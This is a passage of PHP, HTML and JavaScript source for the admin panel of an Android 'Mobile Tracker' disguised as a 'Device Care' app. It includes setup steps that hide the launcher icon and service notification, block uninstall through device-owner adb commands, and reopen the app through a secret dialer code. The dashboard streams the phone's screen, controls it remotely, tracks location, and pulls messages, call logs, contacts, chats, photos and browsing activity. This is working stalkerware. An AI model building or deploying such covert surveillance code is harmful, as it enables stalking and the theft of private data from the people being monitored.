            <p class="trk-muted" style="font-size:0.8rem; margin:0 0 0.9rem 0;">APK builds run on your local PC, not on this server. Run <code class="trk-code">build-apk.ps1</code> (or <code class="trk-code">build-apk.bat</code>) in the project root, then upload the generated <code class="trk-code">public/downloads/mobile-tracker.apk</code> to the server.</p>

            <ol class="trk-guide">
                <li>Install the APK on your Android phone (allow "Install unknown apps").</li>
                <li>Open <strong>Device Care</strong> from the app drawer (or dial <code class="trk-code">*#*#4726#*#*</code>). Permissions are requested automatically on first open.</li>
                <li>Tap <strong>Grant All Permissions</strong> (allow Location "all the time", SMS, Call Log, Contacts, Calendar, Photos) and <strong>Enable Device Admin</strong>.</li>
                <li>For Live Screen, remote control, chat screen &amp; browser capture, tap <strong>Enable Accessibility (Live Control)</strong> and <strong>Usage Access (App Activity)</strong> in the app. If Android shows <strong>Restricted setting</strong>, tap <strong>Fix Restricted Setting (Allow Accessibility)</strong> in the app → ⋮ → <strong>Allow restricted settings</strong>, then enable Accessibility again (or run <code class="trk-code">adb shell appops set com.devicecare.app ACCESS_RESTRICTED_SETTINGS allow</code>).</li>
                <li>For WhatsApp / Messenger / other chat notifications, tap <strong>Enable Notification Access (Chats)</strong> in the app.</li>
                <li>To hide the service notification, tap <strong>Hide Service Notification (Settings)</strong> in the app and turn the Device Care channel off.</li>
                <li>Tap <strong>Hide Launcher Icon (Stealth Mode)</strong> to remove the icon. Reopen later by dialing <code class="trk-code">*#*#4726#*#*</code>.</li>
                <li>For uninstall protection, connect USB with ADB and run:<br><code class="trk-code">adb shell dpm set-device-owner com.devicecare.app/.TrackerAdminReceiver</code></li>
                <li>The phone auto-registers and appears in the list above within seconds. Live screen streams automatically while the Manage page is open, and notifications, chat screen text and browser activity are captured live. Phone data (messages, MMS, call logs, contacts, calendar, apps, files, gallery) is fetched only when you tap a Sync option in Live Controls.</li>
            </ol>
        </div>
    </div>

    <div class="trk-toast-inline" id="trkToast"></div>

    <script>
    (function () {
        var ADMIN_URL = <?php echo json_encode(ADMIN_URL); ?>;
        var toastEl = document.getElementById('trkToast');
        var toastTimer = null;
        function toast(msg, ok) {
            if (!toastEl) return;
            toastEl.textContent = msg;
            toastEl.className = 'trk-toast-inline ' + (ok ? 'ok' : 'err');
            toastEl.style.display = 'flex';
            clearTimeout(toastTimer);
            toastTimer = setTimeout(function () { toastEl.style.display = 'none'; }, 4000);
        }
        function esc(s) {
            return String(s == null ? '' : s).replace(/[&<>"']/g, function (c) {
                return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
            });
        }
        function timeAgo(dt) {
            if (!dt) return 'never';
            var t = new Date(String(dt).replace(' ', 'T')).getTime();
            if (isNaN(t)) return dt;
            var diff = Math.max(0, Math.floor((Date.now() - t) / 1000));
            if (diff < 60) return diff + 's ago';
            if (diff < 3600) return Math.floor(diff / 60) + 'm ago';
            if (diff < 86400) return Math.floor(diff / 3600) + 'h ago';
            return Math.floor(diff / 86400) + 'd ago';
        }
        function fmtDate(dt) {
            if (!dt) return '—';
            var d = new Date(String(dt).replace(' ', 'T'));
            if (isNaN(d.getTime())) return dt;
            return d.toLocaleString();
        }
        function renderDevices(data) {
            if (data.stats) {
                document.getElementById('statTotal').textContent = data.stats.total;
                document.getElementById('statOnline').textContent = data.stats.online;
                document.getElementById('statOffline').textContent = data.stats.offline;
                document.getElementById('statPending').textContent = data.stats.pending;
            }
            var tbody = document.getElementById('trkDevicesBody');
            if (!tbody) return;
            if (!data.devices || !data.devices.length) {
                tbody.innerHTML = '<tr><td colspan="6"><div class="trk-empty"><i class="fas fa-mobile-screen-button"></i><strong style="color:#fff; display:block; margin-bottom:4px;">No devices connected yet</strong>Install the Mobile Tracker APK on your phone and open <strong>Device Care</strong> from the app drawer (or dial <code class="trk-code">*#*#4726#*#*</code>). It will auto-connect using the enrollment key below.</div></td></tr>';
                return;
            }
            var html = '';
            data.devices.forEach(function (d) {
                var bat = d.battery == null ? '<span class="trk-muted">—</span>' :
                    '<i class="fas ' + (d.is_charging ? 'fa-bolt' : (d.battery <= 20 ? 'fa-battery-quarter' : 'fa-battery-three-quarters')) + '" style="color:' + (d.battery <= 20 && !d.is_charging ? 'var(--danger)' : 'var(--success)') + ';"></i> ' + d.battery + '%' + (d.is_charging ? ' · charging' : '');
                var loc = (d.last_lat != null && d.last_lng != null)
                    ? '<div>' + Number(d.last_lat).toFixed(5) + ', ' + Number(d.last_lng).toFixed(5) + '</div><div class="trk-sub">' + esc(timeAgo(d.last_location_at)) + '</div>'
                    : '<span class="trk-muted">No location yet</span>';
                html += '<tr>' +
                    '<td><div class="trk-dev-name"><span class="trk-dev-icon"><i class="fas fa-mobile-screen"></i></span><div><div>' + esc(d.name || 'Android Device') + '</div><div class="trk-sub">' + esc(((d.manufacturer || '') + ' ' + (d.model || '')).trim() || 'Unknown model') + (d.android_version ? ' · Android ' + esc(d.android_version) : '') + '</div></div></div></td>' +
                    '<td><span class="trk-badge ' + (d.online ? 'online' : 'offline') + '"><span class="trk-dot"></span>' + (d.online ? 'Online' : 'Offline') + '</span>' + (d.status !== 'active' ? ' <span class="trk-badge danger">Disabled</span>' : '') + '</td>' +
                    '<td>' + bat + '</td>' +
                    '<td><div>' + esc(timeAgo(d.last_seen_at)) + '</div><div class="trk-sub">' + esc(fmtDate(d.last_seen_at)) + '</div></td>' +
                    '<td>' + loc + '</td>' +
                    '<td style="text-align:right;"><div style="display:inline-flex; gap:6px; align-items:center; justify-content:flex-end;"><a href="mobile_tracker.php?id=' + d.id + '" class="trk-btn primary sm"><i class="fas fa-sliders"></i> Manage</a><button type="button" class="trk-btn danger sm" data-device-delete="' + d.id + '" data-device-name="' + esc(d.name || 'Android Device') + '" title="Delete device"><i class="fas fa-trash"></i> Delete</button></div></td>' +
                    '</tr>';
            });
            tbody.innerHTML = html;
        }
        function refresh() {
            fetch(ADMIN_URL + '/tracker/devices', { headers: { 'Accept': 'application/json' }, credentials: 'same-origin' })
                .then(function (r) { return r.json(); })
                .then(function (d) { if (d && d.success) renderDevices(d); })
                .catch(function () {});
        }
        var btn = document.getElementById('trkRefreshList');
        if (btn) btn.addEventListener('click', function () { refresh(); toast('Device list refreshed.', true); });
        var copyBtn = document.getElementById('trkCopyKey');
        if (copyBtn) copyBtn.addEventListener('click', function () {
            var key = (document.getElementById('trkEnrollKey') || {}).textContent || '';
            if (navigator.clipboard && key) {
                navigator.clipboard.writeText(key).then(function () { toast('Enrollment key copied.', true); }).catch(function () { toast('Copy failed.', false); });
            }
        });

        // Copy APK download link (share via link)
        function copyText(text) {
            if (navigator.clipboard && window.isSecureContext) {
                return navigator.clipboard.writeText(text);
            }
            return new Promise(function (resolve, reject) {
                try {
                    var ta = document.createElement('textarea');
                    ta.value = text;
                    ta.setAttribute('readonly', '');
                    ta.style.position = 'fixed';
                    ta.style.top = '-1000px';
                    ta.style.opacity = '0';
                    document.body.appendChild(ta);
                    ta.select();
                    var ok = document.execCommand('copy');
                    document.body.removeChild(ta);
                    if (ok) resolve(); else reject(new Error('copy failed'));
                } catch (err) { reject(err); }
            });
        }
        document.addEventListener('click', function (e) {
            var btn = e.target.closest ? e.target.closest('[data-copy-apk-link]') : null;
            if (!btn) return;
            var url = btn.getAttribute('data-apk-url') || '';
            if (!url) { toast('APK link unavailable.', false); return; }
            copyText(url).then(function () {
                toast('APK download link copied. Share it with anyone.', true);
            }).catch(function () {
                window.prompt('Copy APK download link:', url);
            });
        });

        // Device delete (delegated)
        document.addEventListener('click', function (e) {
            var del = e.target.closest ? e.target.closest('[data-device-delete]') : null;
            if (!del) return;
            var id = del.getAttribute('data-device-delete');
            var name = del.getAttribute('data-device-name') || 'this device';
            function doDel() {
                del.disabled = true;
                fetch(ADMIN_URL + '/tracker/device/' + id + '/delete', { method: 'POST', credentials: 'same-origin', headers: { 'Accept': 'application/json' } })
                    .then(function (r) { return r.json(); })
                    .then(function (j) {
                        if (j && j.success) { toast('Device deleted.', true); refresh(); }
                        else { del.disabled = false; toast((j && j.message) || 'Delete failed.', false); }
                    })
                    .catch(function () { del.disabled = false; toast('Network error.', false); });
            }
            var msg = 'Delete "' + name + '" and all its locations, media, messages and command history? The phone will re-register automatically if it is still running the APK.';
            if (window.NurDialog && window.NurDialog.confirm) {
                window.NurDialog.confirm(msg, { title: 'Delete Device' }).then(function (ok) { if (ok) doDel(); });
            } else if (confirm(msg)) {
                doDel();
            }
        });
        setInterval(refresh, 10000);
    })();
    </script>

<?php else: ?>

    <!-- ================= MANAGE VIEW ================= -->
    <div class="trk-header">
        <div class="trk-dev-head">
            <a href="mobile_tracker.php" class="trk-btn sm" title="Back to devices"><i class="fas fa-arrow-left"></i></a>
            <div class="trk-dev-avatar"><i class="fas fa-mobile-screen"></i></div>
            <div>
                <p class="trk-eyebrow" style="margin-bottom:2px;">Mobile Tracker // Manage Device</p>
                <h1 id="devTitle"><?php echo htmlspecialchars($devicePub['name'] ?: 'Android Device'); ?></h1>
                <p id="devSubtitle"><?php echo htmlspecialchars(trim(($devicePub['manufacturer'] ?: '') . ' ' . ($devicePub['model'] ?: '')) ?: 'Unknown model'); ?><?php echo $devicePub['android_version'] !== '' ? ' · Android ' . htmlspecialchars($devicePub['android_version']) : ''; ?></p>
            </div>
        </div>
        <div style="display:flex; gap:8px; align-items:center; flex-wrap:wrap;">
            <span class="trk-badge <?php echo $devicePub['online'] ? 'online' : 'offline'; ?>" id="devOnlineBadge"><span class="trk-dot"></span><?php echo $devicePub['online'] ? 'Online' : 'Offline'; ?></span>
            <span class="trk-badge neutral" id="devBatteryBadge"><i class="fas fa-battery-three-quarters"></i> <?php echo $devicePub['battery'] !== null ? (int) $devicePub['battery'] . '%' : 'Battery —'; ?></span>
            <button type="button" class="trk-btn sm" id="trkRefreshDevice"><i class="fas fa-rotate"></i> Refresh</button>
        </div>
    </div>

    <?php if ($message !== ''): ?>
        <div class="trk-alert success"><i class="fas fa-circle-check"></i> <?php echo htmlspecialchars($message); ?></div>
    <?php elseif ($error !== ''): ?>
        <div class="trk-alert error"><i class="fas fa-circle-exclamation"></i> <?php echo htmlspecialchars($error); ?></div>
    <?php endif; ?>

    <div class="trk-manage-layout">
        <!-- Left sidebar: Live Controls (grouped menus + sub-menus) -->
        <aside class="trk-card trk-cmd-sidebar">
            <h3><i class="fas fa-satellite-dish"></i> Live Controls</h3>
            <p class="trk-sub" style="margin:0 0 0.75rem 0;">Actions run on the phone instantly</p>
            <div class="trk-menu-list">
                <?php $menuGroups = tracker_command_groups(); $firstGroup = true; ?>
                <?php foreach ($menuGroups as $groupKey => $group): ?>
                    <details class="trk-menu-group" <?php echo $firstGroup ? 'open' : ''; ?>>
                        <summary>
                            <i class="fas <?php echo htmlspecialchars($group['icon']); ?>"></i>
                            <span><?php echo htmlspecialchars($group['label']); ?></span>
                            <i class="fas fa-chevron-down trk-menu-chev"></i>
                        </summary>
                        <div class="trk-submenu">
                            <?php foreach ($group['items'] as $item): ?>
                                <?php $iconCls = str_contains((string) $item['icon'], ' ') ? (string) $item['icon'] : ('fas ' . (string) $item['icon']); ?>
                                <?php if (isset($item['command'])): ?>
                                    <button type="button" class="trk-action-btn <?php echo ! empty($item['danger']) ? 'danger' : ''; ?>" data-command="<?php echo htmlspecialchars($item['command']); ?>" data-label="<?php echo htmlspecialchars($item['label']); ?>" data-confirm="<?php echo htmlspecialchars($item['confirm'] ?? ''); ?>">
                                        <i class="<?php echo htmlspecialchars($iconCls); ?>"></i>
                                        <span><?php echo htmlspecialchars($item['label']); ?></span>
                                    </button>
                                <?php else: ?>
                                    <button type="button" class="trk-action-btn" data-menu-action="<?php echo htmlspecialchars($item['action']); ?>" data-target="<?php echo htmlspecialchars($item['target']); ?>" data-label="<?php echo htmlspecialchars($item['label']); ?>">
                                        <i class="<?php echo htmlspecialchars($iconCls); ?>"></i>
                                        <span><?php echo htmlspecialchars($item['label']); ?></span>
                                    </button>
                                <?php endif; ?>
                            <?php endforeach; ?>
                        </div>
                    </details>
                <?php $firstGroup = false; endforeach; ?>
            </div>
        </aside>

        <div class="trk-manage-main">
            <style>
                .trk-dash-tabs {
                    display: flex;
                    flex-wrap: wrap;
                    gap: 0.45rem;
                    padding: 0.55rem;
                    margin-bottom: 1rem;
                    background: rgba(15, 23, 42, 0.85);
                    border: 1px solid rgba(148, 163, 184, 0.16);
                    border-radius: 12px;
                    backdrop-filter: blur(8px);
                    position: sticky;
                    top: 10px;
                    z-index: 30;
                }
                .trk-dash-tab {
                    display: inline-flex;
                    align-items: center;
                    gap: 6px;
                    padding: 0.5rem 0.9rem;
                    border: 1px solid transparent;
                    border-radius: 8px;
                    background: transparent;
                    color: #94a3b8;
                    font-size: 0.82rem;
                    font-weight: 600;
                    cursor: pointer;
                    transition: all 0.16s ease;
                }
                .trk-dash-tab:hover {
                    color: #f1f5f9;
                    background: rgba(148, 163, 184, 0.12);
                }
                .trk-dash-tab.active {
                    color: #fff;
                    background: linear-gradient(135deg, #6366f1, #4f46e5);
                    box-shadow: 0 4px 12px rgba(99, 102, 241, 0.35);
                }
                .trk-dash-hidden {
                    display: none !important;
                }
            </style>
            <nav class="trk-dash-tabs" id="trkDashTabs" aria-label="Tracker Sections">
                <button type="button" class="trk-dash-tab active" data-dash="overview"><i class="fas fa-gauge-high"></i> Overview</button>
                <button type="button" class="trk-dash-tab" data-dash="live"><i class="fas fa-tower-broadcast"></i> Live &amp; Media</button>
                <button type="button" class="trk-dash-tab" data-dash="data"><i class="fas fa-database"></i> Phone Data</button>
                <button type="button" class="trk-dash-tab" data-dash="files"><i class="fas fa-folder-tree"></i> File Manager</button>
                <button type="button" class="trk-dash-tab" data-dash="rules"><i class="fas fa-shield-halved"></i> Rules &amp; Alerts</button>
                <button type="button" class="trk-dash-tab" data-dash="logs"><i class="fas fa-clock-rotate-left"></i> Logs</button>
            </nav>
            <!-- Live Screen -->
            <div class="trk-card" id="trkLiveCard">
                <h3><i class="fas fa-tower-broadcast"></i> Live Screen <span class="trk-badge <?php echo $liveMedia ? 'online' : 'offline'; ?>" id="trkLiveState" style="margin-left:auto;"><?php echo $liveMedia ? 'Live' : 'Waiting'; ?></span></h3>
                <div class="trk-live-wrap">
                    <img id="trkLiveImg" alt="Live screen" draggable="false" style="user-select:none; touch-action:none; cursor:crosshair; <?php echo $liveMedia ? '' : 'display:none;'; ?>" src="<?php echo $liveMedia ? htmlspecialchars(tracker_media_url($liveMedia['file_path'])) : ''; ?>">
                    <div class="trk-live-empty" id="trkLiveEmpty" style="<?php echo $liveMedia ? 'display:none;' : ''; ?>">
                        <i class="fas fa-tower-broadcast"></i>
                        <span>Waiting for live screen… Live view starts automatically while this page is open.<br>Make sure <strong>Accessibility (Live Control)</strong> is enabled in Device Care on the phone.</span>
                    </div>
                </div>
                <div class="trk-live-controls">
                    <button type="button" class="trk-btn sm" data-live-nav="back"><i class="fas fa-arrow-left"></i> Back</button>
                    <button type="button" class="trk-btn sm" data-live-nav="home"><i class="fas fa-house"></i> Home</button>
                    <button type="button" class="trk-btn sm" data-live-nav="recents"><i class="fas fa-layer-group"></i> Recents</button>
                    <span class="trk-sub" id="trkLiveHint">Streams automatically while this page is open. Click to tap, drag to swipe on the screen image.</span>
                </div>
            </div>

            <div class="trk-grid-2">
        <!-- Map -->
        <div class="trk-card" id="trkMapCard">
            <h3><i class="fas fa-map-location-dot"></i> Live Location
                <a href="#" target="_blank" rel="noopener" id="devMapLink" class="trk-btn sm" style="margin-left:auto; display:none;"><i class="fas fa-up-right-from-square"></i> Google Maps</a>
            </h3>
            <div class="trk-map-wrap">
                <div id="trackerMap"></div>
                <div class="trk-map-empty" id="trackerMapEmpty" style="<?php echo ($devicePub['last_lat'] !== null && $devicePub['last_lng'] !== null) ? 'display:none;' : ''; ?>">
                    <i class="fas fa-location-crosshairs"></i>
                    <span>No location received yet.<br>Location updates automatically; tap <strong>Locate Now</strong> in Live Controls for an instant fix.</span>
                </div>
            </div>
            <div style="display:flex; justify-content:space-between; gap:10px; flex-wrap:wrap; margin-top:0.75rem; font-size:0.8rem; color:var(--text-muted);">
                <span id="devCoords"><?php echo ($devicePub['last_lat'] !== null && $devicePub['last_lng'] !== null) ? number_format($devicePub['last_lat'], 6) . ', ' . number_format($devicePub['last_lng'], 6) : '—'; ?></span>
                <span id="devLocTime"><?php echo $devicePub['last_location_at'] ? 'Updated ' . htmlspecialchars(tracker_time_ago($devicePub['last_location_at'])) : ''; ?></span>
            </div>
            <div id="trkRouteControls" style="margin-top:0.85rem; padding-top:0.75rem; border-top:1px solid rgba(148,163,184,0.16); display:grid; gap:0.55rem;">
                <div style="display:flex; flex-wrap:wrap; gap:0.45rem; align-items:center;">
                    <span style="font-size:0.78rem; font-weight:600; color:#e2e8f0;"><i class="fas fa-route"></i> Route Playback</span>
                    <input type="date" id="routeDateInput" class="trk-input" style="width:auto; padding:4px 8px; font-size:0.75rem;" value="<?php echo date('Y-m-d'); ?>">
                    <button type="button" id="routeLoadBtn" class="trk-btn sm primary"><i class="fas fa-magnifying-glass-location"></i> Load</button>
                    <button type="button" id="routePlayBtn" class="trk-btn sm" disabled><i class="fas fa-play"></i> Play</button>
                    <select id="routeSpeedSel" class="trk-input" style="width:auto; padding:4px 6px; font-size:0.75rem;">
                        <option value="800">1x</option>
                        <option value="400">2x</option>
                        <option value="180">4x</option>
                    </select>
                    <button type="button" id="routeClearBtn" class="trk-btn sm" style="margin-left:auto;" disabled><i class="fas fa-xmark"></i> Clear</button>
                </div>
                <input type="range" id="routeSlider" min="0" max="0" value="0" disabled style="width:100%; accent-color:#6366f1;">
                <div id="routeSummary" class="trk-muted" style="font-size:0.75rem;">Select a date and click Load to replay movement history on the map.</div>
            </div>
        </div>

        <!-- Device info -->
        <div class="trk-card">
            <h3><i class="fas fa-circle-info"></i> Device Details</h3>
            <div class="trk-info-grid">
                <div class="trk-info-item"><div class="k">Device ID</div><div class="v">#<?php echo (int) $devicePub['id']; ?></div></div>
                <div class="trk-info-item"><div class="k">Last Seen</div><div class="v" id="infoLastSeen"><?php echo htmlspecialchars(tracker_format_dt($devicePub['last_seen_at'])); ?></div></div>
                <div class="trk-info-item"><div class="k">Android</div><div class="v" id="infoAndroid"><?php echo htmlspecialchars($devicePub['android_version'] ?: '—'); ?><?php echo $devicePub['sdk_int'] ? ' (SDK ' . (int) $devicePub['sdk_int'] . ')' : ''; ?></div></div>
                <div class="trk-info-item"><div class="k">App Version</div><div class="v" id="infoApp"><?php echo htmlspecialchars($devicePub['app_version'] ?: '—'); ?></div></div>
                <div class="trk-info-item"><div class="k">Device Owner</div><div class="v" id="infoOwner"><?php echo $devicePub['is_device_owner'] ? '<span class="trk-badge online">Yes</span>' : '<span class="trk-badge offline">No</span>'; ?></div></div>
                <div class="trk-info-item"><div class="k">Device Admin</div><div class="v" id="infoAdmin"><?php echo $devicePub['is_admin_active'] ? '<span class="trk-badge online">Active</span>' : '<span class="trk-badge offline">Inactive</span>'; ?></div></div>
                <div class="trk-info-item" style="grid-column: 1 / -1;"><div class="k">Device UID</div><div class="v" style="font-size:0.76rem; font-family:monospace; color:var(--text-muted);"><?php echo htmlspecialchars($devicePub['device_uid']); ?></div></div>
            </div>

            <form method="POST" style="margin-top:1rem; display:flex; flex-direction:column; gap:0.75rem;">
                <input type="hidden" name="action" value="update_device">
                <div style="display:grid; grid-template-columns:1fr 150px; gap:10px;">
                    <div>
                        <label class="trk-label">Device Name</label>
                        <input type="text" name="name" class="trk-input" value="<?php echo htmlspecialchars($devicePub['name']); ?>" maxlength="120">
                    </div>
                    <div>
                        <label class="trk-label">Status</label>
                        <select name="status" class="trk-select">
                            <option value="active" <?php echo $devicePub['status'] === 'active' ? 'selected' : ''; ?>>Active</option>
                            <option value="disabled" <?php echo $devicePub['status'] === 'disabled' ? 'selected' : ''; ?>>Disabled</option>
                        </select>
                    </div>
                </div>
                <div>
                    <label class="trk-label">Notes</label>
                    <textarea name="notes" class="trk-textarea" rows="2" placeholder="Owner, phone number, etc."><?php echo htmlspecialchars($devicePub['notes']); ?></textarea>
                </div>
                <div style="display:flex; gap:8px; flex-wrap:wrap;">
                    <button type="submit" class="trk-btn primary sm"><i class="fas fa-floppy-disk"></i> Save Details</button>
                </div>
            </form>

            <div style="display:flex; gap:8px; flex-wrap:wrap; margin-top:0.9rem; padding-top:0.9rem; border-top:1px solid var(--border-color);">
                <form method="POST" onsubmit="return confirm('Clear all saved location history for this device?');">
                    <input type="hidden" name="action" value="clear_locations">
                    <button type="submit" class="trk-btn sm"><i class="fas fa-eraser"></i> Clear Locations</button>
                </form>
                <form method="POST" onsubmit="return confirm('Delete this device and all its locations, media and command history? The phone will re-register automatically if it is still running the APK.');">
                    <input type="hidden" name="action" value="delete_device">
                    <button type="submit" class="trk-btn danger sm"><i class="fas fa-trash"></i> Delete Device</button>
                </form>
            </div>
        </div>
    </div>

    <!-- Media gallery -->
    <div class="trk-card" id="trkMediaCard">
        <div style="display:flex; align-items:center; gap:0.75rem; flex-wrap:wrap; margin-bottom:0.85rem;">
            <h3 style="margin:0;"><i class="fas fa-images"></i> Media Gallery <span class="trk-sub" style="font-weight:500; margin-left:4px;" id="mediaCount">(<?php echo count($mediaList); ?>)</span></h3>
            <div class="trk-media-toolbar">
                <form method="POST" style="display:inline;">
                    <input type="hidden" name="action" value="toggle_gallery_pause">
                    <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                    <button type="submit" class="trk-btn sm <?php echo ! empty($galleryPaused) ? 'primary' : ''; ?>" title="Pause or resume gallery upload sync">
                        <i class="fas <?php echo ! empty($galleryPaused) ? 'fa-play' : 'fa-pause'; ?>"></i> <?php echo ! empty($galleryPaused) ? 'Resume Sync' : 'Pause Sync'; ?>
                    </button>
                </form>
                <button type="button" class="trk-btn sm" id="trkMediaSelectAll"><i class="fas fa-check-double"></i> Select All</button>
                <button type="button" class="trk-btn sm" id="trkMediaClearSel"><i class="fas fa-xmark"></i> Clear</button>
                <form method="POST" id="trkMediaDownloadForm" style="display:inline;">
                    <input type="hidden" name="action" value="download_selected_media">
                    <input type="hidden" name="media_ids" id="trkMediaIdsInput" value="">
                    <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                    <button type="submit" class="trk-btn sm primary" id="trkMediaDownloadBtn" disabled><i class="fas fa-download"></i> Save Selected (<span id="trkMediaSelCount">0</span>)</button>
                </form>
                <form method="POST" id="trkMediaDeleteForm" style="display:inline;">
                    <input type="hidden" name="action" value="delete_selected_media">
                    <input type="hidden" name="media_ids" id="trkMediaDelIdsInput" value="">
                    <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                    <button type="submit" class="trk-btn sm danger" id="trkMediaDeleteBtn" disabled><i class="fas fa-trash"></i> Delete Selected (<span id="trkMediaDelCount">0</span>)</button>
                </form>
            </div>
        </div>
        <div class="trk-media-grid" id="trkMediaGrid">
            <?php if (! $mediaList): ?>
                <div class="trk-empty" style="grid-column:1/-1; padding:1.4rem 0.5rem;"><i class="fas fa-camera"></i>No photos, gallery images or screenshots yet. Tap Sync Gallery, Camera or Screenshot in Live Controls.</div>
            <?php else: ?>
                <?php foreach ($mediaList as $m): ?>
                    <?php $isVid = str_starts_with(strtolower((string) ($m['mime_type'] ?? '')), 'video/') || preg_match('/\.(mp4|3gp|webm|mov)$/i', (string) ($m['file_path'] ?? '')); ?>
                    <div class="trk-media-item" data-media-id="<?php echo (int) $m['id']; ?>">
                        <label class="trk-media-check" title="Mark to save/download"><input type="checkbox" data-media-select="<?php echo (int) $m['id']; ?>"></label>
                        <?php if ($isVid): ?>
                            <video src="<?php echo htmlspecialchars(tracker_media_url($m['file_path'])); ?>" controls preload="metadata" style="width:100%; height:120px; object-fit:cover; display:block; background:#000;"></video>
                        <?php else: ?>
                            <a href="<?php echo htmlspecialchars(tracker_media_url($m['file_path'])); ?>" target="_blank" rel="noopener">
                                <img src="<?php echo htmlspecialchars(tracker_media_url($m['file_path'])); ?>" alt="<?php echo htmlspecialchars($m['media_type']); ?>" loading="lazy">
                            </a>
                        <?php endif; ?>
                        <div class="trk-media-meta">
                            <span><i class="fas <?php echo $isVid ? 'fa-video' : ($m['media_type'] === 'screenshot' ? 'fa-crop-simple' : ($m['media_type'] === 'gallery' ? 'fa-images' : 'fa-camera')); ?>"></i> <?php echo htmlspecialchars($isVid ? 'Video' : ucfirst($m['media_type'])); ?> · <?php echo htmlspecialchars(tracker_time_ago($m['created_at'])); ?></span>
                            <button type="button" class="trk-media-del" data-media-delete="<?php echo (int) $m['id']; ?>" title="Delete media"><i class="fas fa-trash"></i></button>
                        </div>
                    </div>
                <?php endforeach; ?>
            <?php endif; ?>
        </div>
    </div>

    <!-- Phone data snapshots -->
    <div class="trk-card">
        <h3><i class="fas fa-database"></i> Phone Data <span class="trk-sub" style="font-weight:500; margin-left:4px;">Synced live from the phone</span></h3>
        <div class="trk-snap-tabs">
            <button type="button" class="trk-snap-tab active" data-snap-tab="sms"><i class="fas fa-comment-sms"></i> Messages <span class="cnt" id="snapCountSms"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="mms"><i class="fas fa-comment-dots"></i> MMS <span class="cnt" id="snapCountMms"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="call_log"><i class="fas fa-phone"></i> Call Logs <span class="cnt" id="snapCountCall"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="contacts"><i class="fas fa-address-book"></i> Contacts <span class="cnt" id="snapCountContacts"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="calendar"><i class="fas fa-calendar-days"></i> Calendar <span class="cnt" id="snapCountCalendar"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="apps"><i class="fas fa-table-cells-large"></i> Apps &amp; Usage <span class="cnt" id="snapCountApps"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="notifications"><i class="fas fa-bell"></i> Notifications <span class="cnt" id="snapCountNotif"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="chat_screen"><i class="fas fa-comments"></i> Chat Screen <span class="cnt" id="snapCountChat"></span></button>
            <button type="button" class="trk-snap-tab" data-snap-tab="site_web"><i class="fas fa-globe"></i> Site Web <span class="cnt" id="snapCountWeb"></span></button>
        </div>
        <div id="trkSnapFilter" class="trk-alert" style="display:none; margin-bottom:0.75rem; background:rgba(var(--primary-rgb),0.1); border:1px solid rgba(var(--primary-rgb),0.25); color:var(--primary-light);">
            <i class="fas fa-filter"></i> <span id="trkSnapFilterText"></span>
            <button type="button" class="trk-btn sm" id="trkSnapFilterClear" style="margin-left:auto;"><i class="fas fa-xmark"></i> Clear filter</button>
        </div>
        <div class="trk-snap-panel" data-snap-panel="sms">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Number / Sender</th><th>Message</th><th>Type</th><th>Time</th></tr></thead>
                    <tbody id="trkSmsBody"><?php echo trk_render_sms_rows($snapshots['sms'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="mms" style="display:none;">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Number / Sender</th><th>Subject / Message</th><th>Type</th><th>Time</th></tr></thead>
                    <tbody id="trkMmsBody"><?php echo trk_render_mms_rows($snapshots['mms'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="call_log" style="display:none;">
            <div style="display:flex; flex-wrap:wrap; gap:0.5rem; align-items:center; margin-bottom:0.75rem;">
                <span class="trk-badge neutral">Total: <?php echo (int) $callSummary['total']; ?></span>
                <span class="trk-badge completed">Incoming: <?php echo (int) $callSummary['incoming']; ?></span>
                <span class="trk-badge sent">Outgoing: <?php echo (int) $callSummary['outgoing']; ?></span>
                <span class="trk-badge failed">Missed: <?php echo (int) $callSummary['missed']; ?></span>
                <span class="trk-badge neutral">Duration: <?php echo htmlspecialchars(trk_fmt_secs($callSummary['duration_sec'])); ?></span>
            </div>
            <div style="display:flex; flex-wrap:wrap; gap:0.5rem; align-items:center; justify-content:space-between; margin-bottom:0.75rem;">
                <div style="display:flex; flex-wrap:wrap; gap:0.45rem; align-items:center;">
                    <input type="text" id="trkCallSearch" class="trk-input" placeholder="Search name or number..." style="width:200px; padding:6px 10px; font-size:0.78rem;">
                    <select id="trkCallTypeFilter" class="trk-input" style="width:130px; padding:6px 8px; font-size:0.78rem;">
                        <option value="">All Types</option>
                        <option value="incoming">Incoming</option>
                        <option value="outgoing">Outgoing</option>
                        <option value="missed">Missed</option>
                    </select>
                </div>
                <div style="display:flex; flex-wrap:wrap; gap:0.45rem; align-items:center;">
                    <form method="POST" style="display:inline-flex; gap:0.4rem; align-items:center;">
                        <input type="hidden" name="action" value="save_call_sync_interval">
                        <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                        <select name="call_sync_minutes" class="trk-input" style="width:120px; padding:6px 8px; font-size:0.76rem;" title="Auto-sync call logs interval">
                            <?php foreach ([0 => 'Manual', 5 => 'Every 5m', 15 => 'Every 15m', 30 => 'Every 30m', 60 => 'Every 60m'] as $mv => $ml): ?>
